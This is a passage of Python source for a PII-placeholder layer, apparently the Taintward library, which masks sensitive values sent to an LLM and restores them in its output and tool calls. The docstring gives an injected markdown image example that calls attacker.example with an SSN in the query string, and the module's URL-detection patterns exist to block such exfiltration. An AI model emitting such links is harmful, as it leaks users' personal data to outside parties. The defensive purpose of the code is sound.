"""Consistent placeholders for the LLM, and restore on the way back.

The problem with masks: when the model gets ``[PII]`` it cannot do its job.
"Write to [PII] about her tax form" has lost who the letter is for, and two
different people both become ``[PII]``.

Placeholders fix that. Every sensitive value sent to the LLM is replaced by a
typed, numbered, stable placeholder::

    "Alice Lee"            -> <PERSON_1>
    "234-12-1234"          -> <SSN_1>
    "AKIAIOSFODNN7EXAMPLE" -> <AWS_KEY_1>
    "bob@example.com"      -> <EMAIL_1>

Within one run (one conversation) the same value always gets the same
placeholder and different values get different numbers, so the model can
still reason about "who is who". The model writes its answer and its tool
calls with the placeholders, and Taintward swaps them back:

    model answer -> caller (end user)     real values
    model tool call -> any tool           real values first, then the tool's
                                          normal destination gate runs
                                          (internal: reversible token,
                                          external/log/rag: mask, unless the
                                          argument is in the tool's allow list)

The map (placeholder -> real value) is kept in memory for the run only. It is
never sent anywhere and it is cleared when the run ends. For long-lived
conversations it can be backed by a token vault (``taintward.sdk.vault``), keyed by a
conversation id; the vault entries are tagged with a subject so one call to
``forget_conversation()`` erases them.

``PlaceholderMap.find_known`` also lets the redactor redact a value the map
already knows even when the detector misses it in a new context (for example
a bare name in a tool argument), so restoring never lets a known value slip
past the gate.

Placeholders inside a link or image address are not restored (gap G1 in
docs/threat-model.md): an injected ``![x](https://attacker.example/?d=<SSN_1>)``
would otherwise become an image request that carries the real SSN as soon
as the answer is rendered as markdown or HTML. They stay as placeholders and
are reported as ``blocked``. The check looks at the text as the model wrote it
and at the text with the real values in it, because a value can be a part of
an address, too (``<IP_1>/?d=<SSN_1>``). ``restore_in_urls=True`` (or
``TAINTWARD_RESTORE_IN_URLS=1``) turns the check off.
"""

from __future__ import annotations

import bisect
import contextlib
import contextvars
import hashlib
import hmac
import itertools
import json
import logging
import os
import re
import string
import threading
import unicodedata
from dataclasses import dataclass
from typing import Any, Collection, Container, Iterable, Iterator, Mapping

from taintward.core.doe import Sensitivity

# <PERSON_1>, < PERSON_1 >, <person_1>, &lt;PERSON_1&gt; (HTML-escaped)
PLACEHOLDER_RE = re.compile(
    r"(?:<|&lt;)\s*([A-Za-z][A-Za-z0-9_]*?)_(\d{1,6})\s*(?:>|&gt;)"
)

# Tolerant restore: forms real models write instead of <PERSON_1>. Measured
# with bench/placeholders (see docs/placeholders-eval.md). Three shapes:
#
#   bracketed  [PERSON_1] {PERSON_1} {{PERSON_1}} (PERSON_1) <Person 1>
#              <PERSON-1> \<PERSON\_1\> «PERSON_1» ＜PERSON_1＞ 【PERSON_1】
#   bare       PERSON_1, Person_1, PERSON\_1 (markdown escaped)
#   spaced     Person 1, PERSON 1, Person-1 (only when unambiguous, see
#              PlaceholderMap._spaced_ok)
#
# A form is restored only when it names a placeholder that is in this run's
# map, so text like "[Step 1]" or "Table 2" is never touched.
# Any letters, also full-width and CJK: models translate labels ("<名前_1>").
_WORD = r"[^\W\d_][^\W_]*"
_SEP = r"(?:\\?[_＿]|[ \-])"
_OPEN = r"\\?(?:<|&lt;|\{\{|\[\[|\[|\{|\(|«|‹|〈|《|＜|【|「|『)"
_CLOSE = r"\\?(?:>|&gt;|\}\}|\]\]|\]|\}|\)|»|›|〉|》|＞|】|」|』)"
_TOLERANT_RE = re.compile(
    r"(?P<exact>(?:<|&lt;)\s*(?P<elabel>[A-Za-z][A-Za-z0-9_]*?)_(?P<enum>\d{1,6})\s*(?:>|&gt;))"
    rf"|(?P<open>{_OPEN})[ \t]*(?P<blabel>{_WORD}(?:{_SEP}{_WORD})*?){_SEP}?"
    rf"(?P<bnum>\d{{1,6}})[ \t]*{_CLOSE}"
    rf"|(?<![\w\\])(?P<ulabel>{_WORD}(?:\\?[_＿]{_WORD})*?)\\?[_＿](?P<unum>\d{{1,6}})(?!\w)"
    rf"|(?<![\w\\])(?P<slabel>[A-Za-z]+)[ \-](?P<snum>\d{{1,3}})(?![\w])(?![.,]\d)"
)
# The exact form <PERSON_1> on its own (what the redactor writes).
_EXACT_RE = re.compile(r"(?:<|&lt;)\s*[A-Za-z][A-Za-z0-9_]*?_\d{1,6}\s*(?:>|&gt;)")
# A bare form glued to a word before or after it ("EXAMPLEPERSON_1",
# "PERSON_1ghp_..."), see reserve().
_GLUED_RE = re.compile(r"([^\W\d_][^\W\d]{0,39})\\?[_＿](\d{1,6})")
# <PERSON> with no number: the model dropped the number (never restored).
_NUMBERLESS_RE = re.compile(r"(?:<|&lt;|\[)\s*([A-Za-z][A-Za-z_]*)\s*(?:>|&gt;|\])")

# Other names models use for a label, mostly from translating the
# placeholder. Used only for the bracketed and bare forms, and only when the
# alias is not itself a label in the map.
_ALIASES = {
    "NAME": "PERSON", "PERSONA": "PERSON", "PERSONNE": "PERSON", "PERSONE": "PERSON",
    "PERSOON": "PERSON", "NOMBRE": "PERSON", "NOM": "PERSON",
    "MAIL": "EMAIL", "E_MAIL": "EMAIL", "CORREO": "EMAIL", "COURRIEL": "EMAIL",
    "TELEFONO": "PHONE", "TELEFON": "PHONE", "TELEPHONE": "PHONE", "TEL": "PHONE",
    "SOZIALVERSICHERUNGSNUMMER": "SSN",
    "TARJETA": "CARD", "CARTE": "CARD", "KARTE": "CARD", "CREDIT_CARD": "CARD",
    # Japanese / Chinese
    "名前": "PERSON", "氏名": "PERSON", "姓名": "PERSON", "名字": "PERSON", "人物": "PERSON",
    "メールアドレス": "EMAIL", "メール": "EMAIL", "电子邮件": "EMAIL", "邮箱": "EMAIL",
    "電話番号": "PHONE", "电话": "PHONE", "电话号码": "PHONE",
}

# Detector entity type -> short placeholder label.
_LABELS = {
    "PERSON": "PERSON",
    "US_SSN": "SSN",
    "USA_SSN": "SSN",
    "EMAIL_ADDRESS": "EMAIL",
    "PHONE_NUMBER": "PHONE",
    "AWS_ACCESS_KEY": "AWS_KEY",
    "GITHUB_TOKEN": "GITHUB_TOKEN",
    "GENERIC_API_KEY": "API_KEY",
    "CREDIT_CARD": "CARD",
    "IBAN_CODE": "IBAN",
    "IP_ADDRESS": "IP",
    "US_BANK_NUMBER": "BANK_ACCOUNT",
    "US_DRIVER_LICENSE": "DRIVER_LICENSE",
    "US_PASSPORT": "PASSPORT",
    "LOCATION": "LOCATION",
    "DATE_TIME": "DATE",
    "URL": "URL",
    "ORGANIZATION": "ORG",
    "IN_AADHAAR": "AADHAAR",
    "IN_PAN": "PAN",
    "OVERSIZE_VALUE": "TOO_LARGE",
    "UNSCANNED_VALUE": "UNSCANNED",
}

# Labels that look like Taintward placeholders even when this map does not
# have them: an unknown <PHONE_1> is worth a warning, an unknown [Step 1] is not.
_VOCAB = frozenset(set(_LABELS.values()) | set(_ALIASES) | {"SECRET", "PII"})

_LABEL_SAFE = re.compile(r"[^A-Z0-9]+")

# Known values shorter than this are not force-redacted by find_known: a two
# letter value would match inside too many unrelated words.
_MIN_KNOWN_LEN = 3
_ALNUM = frozenset(string.digits + string.ascii_letters)
_DIGITS = frozenset(string.digits)
_SEPARATOR = re.compile(r"[\W_]")


def _is_long(value: str) -> bool:
    """With a space, a dash, an "@"... in it, this is not a part of a word by
    chance: ``find_known`` also finds it with letters right next to it."""
    return len(value) >= 6 and _SEPARATOR.search(value) is not None


def _known_at(firsts: str) -> re.Pattern[str]:
    """Every place where a known value may start: not inside a word, but for
    long values. ``firsts``: the characters that these start with."""
    inside = f"|(?=[{re.escape(firsts)}])" if firsts else ""
    return re.compile(rf"(?:(?<![0-9A-Za-z]){inside})(?=(.{{{_MIN_KNOWN_LEN}}}))", re.DOTALL)


_AROUND = 64  # characters around a value that decide whether find_known finds it

# Link and image addresses (gap G1). A placeholder is inside one when
# * the word it is part of starts a URL: a scheme, "www.", or a host written
#   as "//host", "\\\\host" or "/\\host". Browsers also take "https:host" and
#   read "\\" as "/". A JSON text inside the text may write "/" as "\\/" or
#   "\\u002f",
# * the word before it holds a bare host and a path or query
#   ("attacker.example/<SSN_1>"): chat apps turn such text into a link and
#   often fetch it for a preview,
# * it is in an address in angle brackets ("<https://host/a b>"), a markdown
#   link target or an HTML URL attribute that is still open. Those may hold
#   spaces and may start on the next line; a blank line ends them,
# * it is in the address of a markdown reference definition ("[1]: /a?b"),
# * it is glued to a host name after it ("<SSN_1>.attacker.example",
#   "<SSN_1>-x.evil.com", "<SSN_1>@evil.com"): a DNS lookup of that name
#   would send the value to the owner of the domain. That needs two more
#   parts: "<PERSON_1>.pdf" and "Hello <PERSON_1>.Thanks" are ordinary text.
# The rules are for the text as the model wrote it and for the text with the
# real values in it, see _in_links().
# Every pattern reads the text once: none may go back over it per match.
_URL_START = re.compile(
    r"[a-z0-9+.\-]://"
    r"|(?<![a-z0-9+.\-])(?:(?:https?|wss?|ftp):(?=[^\s])|file:[/\\]{2})"
    r"|(?<!\w)www\.|(?<![a-z])(?:mailto|data):"
    r"|\\u00(?:2f|3a)"
    r"""|(?:(?<![^ \t\n\xa0])|[=<("'\[])[/\\]{2,}(?=[^\s/\\"'])""", re.I)
_BARE_HOST = re.compile(  # as its group 1: the end of the host is enough
    r"(?<![\w.%+\-])[\w.%+\-]+@[\w.\-]+"  # a mail address, which is no host
    r"|((?:[^\W_]\.(?:xn--[a-z0-9\-]+|[^\W\d_]{2,63})|(?<![^\W_])(?<![^\W_]\.)(?:\d{1,3}\.){3}\d{1,3})"
    r"\.?(?::\d{1,5})?\\*[/?#])", re.I)
_REF_DEF = re.compile(r"(?<![^\n])[ \t]{0,3}\[[^\]\n]{1,999}\]:[ \t]+[^\s]")  # Markdown has the same limit
_ANGLE = re.compile(  # up to its ">", over a <SSN_1> in it
    r"(<[ \t]*(?:[a-z][a-z0-9+.\-]*://|(?:https?|wss?|ftp):|file:[/\\]{2}|www\.|[/\\]{2,}))"
    r"[^<>\n\\]*(?:(?:\\.|<[^<>\n]*>)[^<>\n\\]*)*", re.I)
_MD_TARGET = re.compile(r"(\]\()[^)]*")
_URL_ATTR_NAME = r"(?<!\w)(?:href|src|srcset|action|formaction|poster|background|cite|ping|data|style)"
_URL_ATTR = re.compile(_URL_ATTR_NAME + r"""\s*=\s*(["']?)""", re.I)
_URL_ATTR_AT_END = re.compile(_URL_ATTR_NAME + r"\s*=?\s*\Z", re.I)
# "< " and then "https://host/a b>", "[1]: " and then "/a?b".
_ADDRESS_NEXT = re.compile(
    r"<[ \t]*\Z|(?<![^\n])(?:[ \t]{0,3}\[[^\]\n]{0,999}(?:\]:?[ \t]*)?|[ \t]{1,3})\Z")
# "<https://host/a <b" and then ">c": _ANGLE goes on.
_ANGLE_REST = re.compile(r"(?:<[^<>\n]*|\\)?\Z")
# A placeholder in a tag does not end it: its value takes the place of the "<" and ">".
_IN_TAG = r"<\s*[a-z][\w \-\\]*\d\s*\\?>"
_TAG = re.compile(  # an HTML tag up to its ">"; one in quotes does not end it
    rf"""<[a-z][^<>"']*(?:(?:"[^"]*(?:"|\Z)|'[^']*(?:'|\Z)|{_IN_TAG})[^<>"']*)*""", re.I)
_UNQUOTED = re.compile(rf"[^\s<>]*(?:(?:{_IN_TAG}|<)[^\s<>]*)*", re.I)  # an attribute's value
_WORD_END = re.compile(r"[ \t\n]")
_BLANK_LINE = re.compile(r"\n[ \t]*\n")
# What follows a placeholder that is part of a host name, or of a mail address.
_HOST_AFTER = re.compile(r"[\w\-]*\.[\w\-]+\.[\w\-]")
_MAIL_AFTER = re.compile(r"[\w.%+\-]*@\w")
# A tail that may still become one of them (a stream holds it back).
_AFTER_PARTIAL = re.compile(r"[\w.%+\-]*@?")
# Longest host name: no more text than this after a placeholder matters.
_HOST_MAX = 256


def restore_in_urls_default() -> bool:
    from taintward.sdk.envflags import env_flag
    return env_flag("TAINTWARD_RESTORE_IN_URLS", False)


def _link_spans(text: str) -> tuple[list[int], list[int]]:
    """The addresses in one paragraph: where each starts, in order, and how
    far the ones up to it reach."""
    def end_of(pattern: re.Pattern, pos: int) -> int:
        m = pattern.search(text, pos)
        return m.start() if m else len(text)

    spans: list[tuple[int, int]] = []
    urls = [m.end() for m in _URL_START.finditer(text)]
    for found in (urls, (m.end() for m in _BARE_HOST.finditer(text) if m[1]),
                  (m.end() for m in _REF_DEF.finditer(text))):
        end = -1
        for start in found:
            if start > end:  # else in the same word as the one before
                end = end_of(_WORD_END, start)
                spans.append((start, end))
    spans += [(m.end(1), m.end()) for m in _ANGLE.finditer(text)]
    spans += [(m.end(1), m.end()) for m in _MD_TARGET.finditer(text)]
    tags = _TAG.finditer(text)
    tag, unquoted_end = next(tags, None), -1
    for m in _URL_ATTR.finditer(text):
        while tag is not None and tag.end() <= m.start():
            tag = next(tags, None)
        in_tag = tag is not None and tag.start() < m.start()
        start, quote = m.end(), m.group(1)
        if quote:
            end = text.find(quote, start)
            end = len(text) if end < 0 else end
            if not in_tag:  # data="..." in code: only a value with a URL in it
                i = bisect.bisect_left(urls, start)
                start = urls[i] if i < len(urls) else len(text) + 1
        elif in_tag and start > unquoted_end:
            m_value = _UNQUOTED.match(text, start)  # matches always, maybe nothing
            end = unquoted_end = m_value.end() if m_value else start
        else:
            continue
        if start <= end:
            spans.append((start, end))
    spans.sort()
    return [s for s, _ in spans], list(itertools.accumulate((e for _, e in spans), max))


def _open_at_end(text: str) -> bool:
    """May an address or a tag that starts in ``text`` (which ends with a
    line break or a space) go on after it?"""
    parts = itertools.chain(_MD_TARGET.finditer(text), _TAG.finditer(text))
    values = (m for m in _URL_ATTR.finditer(text) if m.group(1))
    last_word = max(0, len(text.rstrip()) - 20)
    return (any(m.end() == len(text) for m in parts)
            or any(_ANGLE_REST.match(text, m.end()) for m in _ANGLE.finditer(text))
            or any(text.find(m.group(1), m.end()) < 0 for m in values)
            or _URL_ATTR_AT_END.search(text, last_word) is not None
            or _ADDRESS_NEXT.search(text, text.rfind("\n", 0, last_word + 1) + 1) is not None)


def _still_needed(text: str) -> str:
    """``text`` without the start that no link of the text after it is in. At
    least _AROUND characters stay, for a look at what is next to a value."""
    end = len(text) - _AROUND
    start = 0
    for m in _BLANK_LINE.finditer(text, 0, max(0, end)):
        start = m.end()
    line = text.rfind("\n", start, max(start, end)) + 1
    if line and not _open_at_end(text[start:line]):
        start = line
    word = text.rfind(" ", start, max(start, end))
    if word > start and not _open_at_end(text[start:word + 1]):
        return "." + text[word:]  # a dot: this is not the start of a line
    return text[start:]


class _Links:
    """Which parts of a text are inside a link or image address (gap G1).
    Reads only the paragraphs it is asked about, each of them once."""

    def __init__(self, text: str) -> None:
        self._text = text
        self._starts = [0, *(m.end() for m in _BLANK_LINE.finditer(text))]
        self._ends = [*(m.start() for m in _BLANK_LINE.finditer(text)), len(text)]
        self._spans: dict[int, tuple[list[int], list[int]]] = {}

    def inside(self, pos: int, end: int | None = None, *, mail: bool = True) -> bool:
        """Is position ``pos`` inside an address? ``end`` is where the
        placeholder that starts at ``pos`` ends: the text after it is checked
        too (part of a host name or, with ``mail``, of a mail address)."""
        if end is not None and (_HOST_AFTER.match(self._text, end, end + _HOST_MAX)
                                or mail and _MAIL_AFTER.match(self._text, end, end + _HOST_MAX)):
            return True
        n = bisect.bisect_right(self._starts, pos) - 1
        base = self._starts[n]
        if n not in self._spans:
            self._spans[n] = _link_spans(self._text[base:self._ends[n]])
        starts, reach = self._spans[n]
        i = bisect.bisect_right(starts, pos - base) - 1
        return i >= 0 and reach[i] >= pos - base


def in_url(text: str, pos: int, end: int | None = None) -> bool:
    """Is position ``pos`` of ``text`` inside a link or image address? ``end``
    is where the placeholder that starts at ``pos`` ends: the text after it
    is checked too (part of a host name)."""
    return _Links(text).inside(pos, end)


def _in_links(text: str, edits: list[tuple[int, int, str]], before: str = "", shown: str | None = None) -> set[int]:
    """Which of the ``edits`` (a placeholder and its real value) are in a link
    or image address (gap G1)? The positions where they start.

    A real value can be a part of the address, too: "<IP_1>/?d=<SSN_1>",
    "<SSN_1>.<PERSON_1>.com". So this looks at the text as the model wrote it,
    and then at the text with the values that are not in a link in it, until
    no more are found. ``before``: the text before ``text`` (a stream).
    ``shown``: the same with its values (see ``_as_part``)."""
    links = _Links(before + text)
    found = {start for start, end, _ in edits if links.inside(len(before) + start, len(before) + end)}
    for _ in range(5):
        if len(found) == len(edits):
            return found
        out = [before if shown is None else shown]
        places, size, at = [], len(out[0]), 0
        for start, end, value in edits:
            if start not in found:
                out += (text[at:start], _as_part(value))
                size += start - at
                places.append((start, size, size + len(value)))
                size, at = size + len(value), end
        links = _Links("".join(out) + text[at:])
        # Not the mail address: "<PERSON_1>-<EMAIL_1>" holds no host of anyone else.
        more = {start for start, pos, end in places if links.inside(pos, end, mail=False)}
        if not more:
            return found
        found |= more
    return {start for start, _, _ in edits}


def _as_part(value: str) -> str:
    """``value`` for a look at the links around it. A space in it must not end
    a link: when the value is in one, it is not put in, and the link goes on."""
    return re.sub(r"\s", "\xa0", value)


def label_for(entity_type: str | None, sensitivity: Sensitivity) -> str:
    """Placeholder label for a detector entity type, e.g. US_SSN -> SSN."""
    if entity_type and entity_type in _LABELS:
        return _LABELS[entity_type]
    if entity_type:
        safe = _LABEL_SAFE.sub("_", entity_type.upper()).strip("_")
        if safe:
            return safe
    return "SECRET" if sensitivity == Sensitivity.SECRET else "PII"


class KnownSpan:
    """A detection-shaped span for a value the map already knows."""

    __slots__ = ("entity_type", "start", "end", "score", "sensitivity", "level")

    def __init__(self, entity_type: str, start: int, end: int, sensitivity: Sensitivity):
        self.entity_type = entity_type
        self.start = start
        self.end = end
        self.score = 1.0
        self.sensitivity = sensitivity
        self.level = 0  # see detect.Detection

    @property
    def is_sensitive(self) -> bool:
        return self.sensitivity.is_sensitive

    def __repr__(self) -> str:  # pragma: no cover
        return f"KnownSpan({self.entity_type}, {self.start}:{self.end})"


class _Entry:
    __slots__ = ("value", "entity_type", "sensitivity")

    def __init__(self, value: str, entity_type: str, sensitivity: Sensitivity):
        self.value = value
        self.entity_type = entity_type
        self.sensitivity = sensitivity

    def stands_at(self, text: str, start: int, end: int) -> bool:
        """The value is at this place of ``text``: is it the value, and not a
        part of another word or number?

        A model writes "<PERSON_1>s Auto" in German, or "SSN<SSN_1>", and gets
        that back with the real value in it."""
        before, after = text[start - 1:start], text[end:end + 1]
        if before not in _ALNUM and after not in _ALNUM:
            return True
        if _is_long(self.value):
            return not (before in _DIGITS and text[start] in _DIGITS or after in _DIGITS and text[end - 1] in _DIGITS)
        return (self.entity_type == "PERSON" and self.value[0].isupper() and before not in _ALNUM
                and after == "s" and text[end + 1:end + 2] not in _ALNUM)


_KEY = os.urandom(32)


def _hash_of(value: str, before: bytes = b"") -> bytes:
    """The key is random, so nobody can find a short value again from its hash."""
    return hashlib.blake2b(before + value.encode("utf-8", "surrogatepass"), digest_size=16, key=_KEY).digest()


@dataclass(frozen=True)
class Names:
    """Which value has which placeholder at one point of a conversation. The
    values are not in it, only a hash of each. With it, a later request gives
    each value the same name again, and none of these names to another value
    (see ``PlaceholderMap.go_on_from``)."""

    of: dict[bytes, str]  # hash of a value -> name. The map adds to it later
    starts: list[bytes]  # a hash of the first 1, 2, 3... of them
    size: int  # so many of them belong to it
    counts: dict[str, int]
    first: int
    reserved: frozenset[str]
    weight: int  # about how many bytes it adds to the ones before it

    def go_on_from(self, other: Names) -> bool:
        """Do these start with all of the other ones?"""
        n = other.size
        return n <= self.size and (not n or self.starts[n - 1] == other.starts[n - 1])


_MOST_LEARNED = 500  # characters of a value


def _unescaped(text: str) -> str:
    """A value the way it stands in JSON."""
    try:
        return str(json.loads(f'"{text}"')) if "\\" in text else text
    except ValueError:
        return text


class PlaceholderMap:
    """Placeholder <-> real value map for one run (one conversation).

    vault: optional ``taintward.sdk.vault`` backend for long-lived conversations. Only
        the public vault API is used (put/get/delete/forget_subject).
    conversation_id: required with ``vault``; names the conversation whose
        placeholders are stored. It is stored only as a keyed hash.
    ttl: lifetime in seconds of vault entries.
    index_key: secret key for the keyed hashes used in vault keys. Default is
        derived from the FPE key (``taintward.sdk.redact.get_redactor().key``), so vault
        keys do not reveal values or conversation ids.
    restore_in_urls: also restore placeholders inside link and image
        addresses. Default False (``TAINTWARD_RESTORE_IN_URLS``), see gap G1.

    Thread safe: frameworks run tools in threads that share the run's map.
    """

    def __init__(self, *, vault: Any = None, conversation_id: str | None = None,
                 ttl: float | None = None, index_key: bytes | None = None,
                 tolerant: bool = True, restore_in_urls: bool | None = None) -> None:
        if vault is not None and not conversation_id:
            raise ValueError("a vault-backed PlaceholderMap needs a conversation_id")
        self._lock = threading.RLock()
        self._by_value: dict[str, str] = {}
        self._by_placeholder: dict[str, _Entry] = {}
        self._counts: dict[str, int] = {}
        self.first = 0  # numbers start behind this one, see start_after()
        # Placeholder names that were already in the input text (a document
        # about <SSN_1>): never given to a value, so restore leaves them as
        # they are. See reserve().
        self._reserved: set[str] = set()
        # The first characters of the known values -> the lengths of the values
        # that start with them, longest first. See find_known().
        self._known: dict[str, tuple[int, ...]] = {}
        self._known_at = _known_at("")
        self._firsts = ""  # see _known_at
        self._labels: set[str] = set()  # PERSON, SSN, ... of the placeholders so far
        # See ``names()``. They can be older than this map (``go_on_from``).
        self._names: dict[bytes, str] = {}
        self._starts: list[bytes] = []
        self._named = 0  # so many placeholders of this map are in them
        self._weighed = 0
        self._older: frozenset[str] = frozenset()
        self._vault = vault
        self._loaded = vault is None  # see load()
        # Placeholders from the vault whose value was not met in this run.
        self.unmet: set[str] = set()
        self.tolerant = tolerant
        self.restore_in_urls = (restore_in_urls_default() if restore_in_urls is None
                                else restore_in_urls)
        self.conversation_id = conversation_id
        self.ttl = ttl
        if vault is not None:
            if index_key is None:
                from taintward.sdk.redact import get_redactor
                index_key = hmac.new(bytes.fromhex(get_redactor().key),
                                     b"taintward-placeholder-index-v1", hashlib.sha256).digest()
            self._index_key = index_key
            conv = self._hash(conversation_id or "")[:24]
            self._prefix = f"taintward-ph:{conv}:"
            self.subject: str | None = f"taintward-conversation:{conversation_id}"
        else:
            self._index_key = b""
            self._prefix = ""
            self.subject = None

    # --- vault helpers -----------------------------------------------------

    def _hash(self, s: str) -> str:
        return hmac.new(self._index_key, s.encode("utf-8", "surrogatepass"), hashlib.sha256).hexdigest()

    def _vput(self, key: str, value: str) -> None:
        self._vault.put(self._prefix + key, value, ttl=self.ttl, subject=self.subject)

    def _vget(self, key: str) -> str | None:
        return self._vault.get(self._prefix + key)

    def load(self) -> None:
        """Read the values of the earlier runs of this conversation, so that
        ``find_known`` finds them, too. Nothing else can find one that only
        its key gave away, in a message that is not sent any more."""
        with self._lock:
            if self._loaded:
                return
            for label in filter(None, (self._vget("l") or "").split(",")):
                for n in range(1, self._count(label) + 1):
                    name = f"<{label}_{n}>"
                    if name not in self._by_placeholder and self._load(name) is not None:
                        self.unmet.add(name)
            self._loaded = True

    def _count(self, label: str) -> int:
        """The highest number that the vault has for this kind of value."""
        try:
            return int(self._vget("n:" + label) or 0)
        except ValueError:
            return 0

    def _load(self, placeholder: str) -> _Entry | None:
        """Read one placeholder entry from the vault into memory."""
        raw = self._vget("p:" + placeholder)
        if raw is None:
            return None
        try:
            rec = json.loads(raw)
            entry = _Entry(rec["v"], rec.get("t", ""), Sensitivity(rec.get("s", "pii")))
        except (ValueError, KeyError, TypeError):
            return None
        self._remember(placeholder, entry)
        return entry

    def _remember(self, placeholder: str, entry: _Entry) -> None:
        self._by_placeholder[placeholder] = entry
        self._labels.add(placeholder[1:-1].rsplit("_", 1)[0])
        self._by_value.setdefault(entry.value, placeholder)
        n, start = len(entry.value), entry.value[:_MIN_KNOWN_LEN]
        if n >= _MIN_KNOWN_LEN and n not in self._known.get(start, ()):
            # A new tuple, not a change in place: find_known takes no lock.
            self._known[start] = tuple(sorted((*self._known.get(start, ()), n), reverse=True))
        if _is_long(entry.value) and entry.value[0] not in self._firsts:
            self._firsts += entry.value[0]
            self._known_at = _known_at(self._firsts)

    # --- public API --------------------------------------------------------

    def placeholder_for(self, value: str, entity_type: str | None = None,
                        sensitivity: Sensitivity = Sensitivity.PII) -> str:
        """The stable placeholder for ``value``; a new one if it is unseen."""
        with self._lock:
            ph = self._by_value.get(value)
            if ph is not None:
                self.unmet.discard(ph)
                return ph
            if self._vault is not None:
                ph = self._vget("i:" + self._hash(value))
                if ph is not None and self._load(ph) is not None:
                    return ph
            entry = _Entry(value, entity_type or "", sensitivity)
            ph = self._names.get(_hash_of(value)) if self._older else None
            if ph in self._older and ph not in self._by_placeholder:
                self._remember(ph, entry)
                return ph
            label = label_for(entity_type, sensitivity)
            n = self._counts.get(label)
            if n is None and self._vault is not None:
                n = self._count(label)
                labels = {label, *(self._vget("l") or label).split(",")}
                self._vput("l", ",".join(sorted(labels)))
            n = (n or self.first) + 1
            ph = f"<{label}_{n}>"
            while ph in self._by_placeholder or ph in self._reserved:  # never reuse a number
                n += 1
                ph = f"<{label}_{n}>"
            self._counts[label] = n
            self._remember(ph, entry)
            if self._vault is not None:
                self._vput("p:" + ph, json.dumps(
                    {"v": value, "t": entity_type or "", "s": sensitivity.value}))
                self._vput("i:" + self._hash(value), ph)
                self._vput("n:" + label, str(n))
            return ph

    def start_after(self, number: int) -> None:
        """Number new values from ``number`` + 1, or higher. For a conversation
        with earlier placeholders that this map does not know."""
        with self._lock:
            self.first = max(self.first, number)
            for label, n in self._counts.items():
                self._counts[label] = max(n, number)

    def names(self) -> Names:
        """Which value has which placeholder so far."""
        with self._lock:
            for name, entry in list(itertools.islice(self._by_placeholder.items(), self._named, None)):
                self._add_name(_hash_of(entry.value), name)
            self._named = len(self._by_placeholder)
            size, new = len(self._names), len(self._names) - self._weighed
            self._weighed = size
            return Names(self._names, self._starts, size, dict(self._counts), self.first,
                         frozenset(self._reserved), 300 + 200 * new)

    def _add_name(self, value: bytes, name: str) -> None:
        if value not in self._names:
            self._names[value] = name
            self._starts.append(_hash_of(name, (self._starts[-1] if self._starts else b"") + value))

    def go_on_from(self, earlier: Iterable[Names]) -> bool:
        """The conversation has answers in it from earlier requests, and the
        model can still know the names of that time: ``earlier``, the newest
        first. Values get them again. One that stood for two values stands for
        none of them now, and neither does one that nobody could restore.
        False: this map has given one of the names to another value, so the
        request needs a map of its own."""
        with self._lock:
            mine, earlier = self.names(), list(earlier)
            newer: list[Names] = []
            found: dict[bytes, str] = {}
            values: dict[str, bytes] = {}
            taken: set[str] = set()
            for names in earlier:
                if any(n.go_on_from(names) for n in newer):
                    continue
                taken |= names.reserved
                if mine.go_on_from(names):
                    continue
                newer.append(names)
                for value, name in list(names.of.items())[:names.size]:
                    if values.setdefault(name, value) != value:
                        taken.add(name)
                    found.setdefault(value, name)
            for value, name in mine.of.items():
                if name in taken or values.get(name, value) != value or found.get(value, name) != name:
                    return False
            for value, name in found.items():
                if name not in taken:
                    self._add_name(value, name)
            self._older |= values.keys() - taken
            for names in earlier:  # also of one without a value
                self.start_after(names.first)
                for label, n in names.counts.items():
                    self._counts[label] = max(n, self._counts.get(label, self.first))
                self.reserve_names(names.reserved)
            return True

    def forgot(self) -> bool:
        """Has it names of earlier requests without the values?"""
        return not self._older <= self._by_placeholder.keys()

    def learn(self, wrote: str, gave: str) -> None:
        """``gave`` is what the application got for ``wrote``, a text of the
        model. Values of earlier requests stand in it in place of their names.
        They count as ``unmet``: no message has given them away yet."""
        at = end = 0
        for m in PLACEHOLDER_RE.finditer(wrote):
            at += m.start() - end
            end = m.end()
            after = wrote[end:end + 1]
            name = _canonical(m)
            for stop in range(at + 1, min(len(gave), at + _MOST_LEARNED) + 1):
                if gave[stop:stop + 1] != after and after not in ("<", "&"):
                    continue
                value = next((v for v in (gave[at:stop], _unescaped(gave[at:stop]))
                              if self._names.get(_hash_of(v)) == name), None)
                if value is not None:
                    break
            else:
                return
            with self._lock:
                if name in self._older and name not in self._by_placeholder:
                    label = name[1:-1].rsplit("_", 1)[0]
                    self._remember(name, _Entry(value, label, Sensitivity.PII))
                    self.unmet.add(name)
            at = stop

    def reserve(self, value: Any) -> None:
        """Mark the placeholder names already written in ``value`` (input
        text, before it is redacted) as taken.

        Without this, a text holding a literal ``<SSN_1>`` next to a real SSN
        gave the SSN that same name, and restore turned both into the SSN.
        A name the map already gave to a value is left as it is."""
        found = set()
        for s in _strings_and_json(value):
            for m in _TOLERANT_RE.finditer(s):
                if m.group("exact"):
                    label, num = m.group("elabel"), m.group("enum")
                elif m.group("blabel"):
                    label, num = m.group("blabel"), m.group("bnum")
                elif m.group("ulabel"):
                    label, num = m.group("ulabel"), m.group("unum")
                else:
                    continue  # "Person 1": only restored when unambiguous
                found.add(f"<{_norm_label(label)}_{int(num)}>")
            # "EXAMPLEPERSON_1", "PERSON_1ghp_...": a bare form glued to a
            # word is not one, but becomes one when that word is redacted.
            # Reserve every label the letters may end with, and every number
            # the digits may start with.
            for m in _GLUED_RE.finditer(s):
                run, digits = m.group(1), m.group(2)
                for i in range(len(run)):
                    label = _norm_label(run[i:])
                    if label and label[0].isalpha():
                        found.update(f"<{label}_{int(digits[:k])}>"
                                     for k in range(1, len(digits) + 1))
        if found:
            self.reserve_names(found)

    def reserve_names(self, names: Collection[str]) -> None:
        """Give none of these placeholder names to a value (see ``reserve``)."""
        with self._lock:
            self._reserved |= set(names) - self._by_placeholder.keys() - self._older

    def reserved_names(self) -> frozenset[str]:
        with self._lock:
            return frozenset(self._reserved)

    def lookup(self, placeholder: str) -> str | None:
        """Real value for a placeholder (any spacing/case variant), or None."""
        m = PLACEHOLDER_RE.fullmatch(placeholder.strip())
        if not m:
            return None
        entry = self._entry(_canonical(m))
        return entry.value if entry else None

    def _entry(self, canonical: str) -> _Entry | None:
        with self._lock:
            entry = self._by_placeholder.get(canonical)
            if entry is None and self._vault is not None:
                entry = self._load(canonical)
            return entry

    def knows_any(self) -> bool:
        """Is there a value that ``find_known`` can find?"""
        if not self._loaded:
            self.load()
        return bool(self._known)

    def find_known(self, text: str,
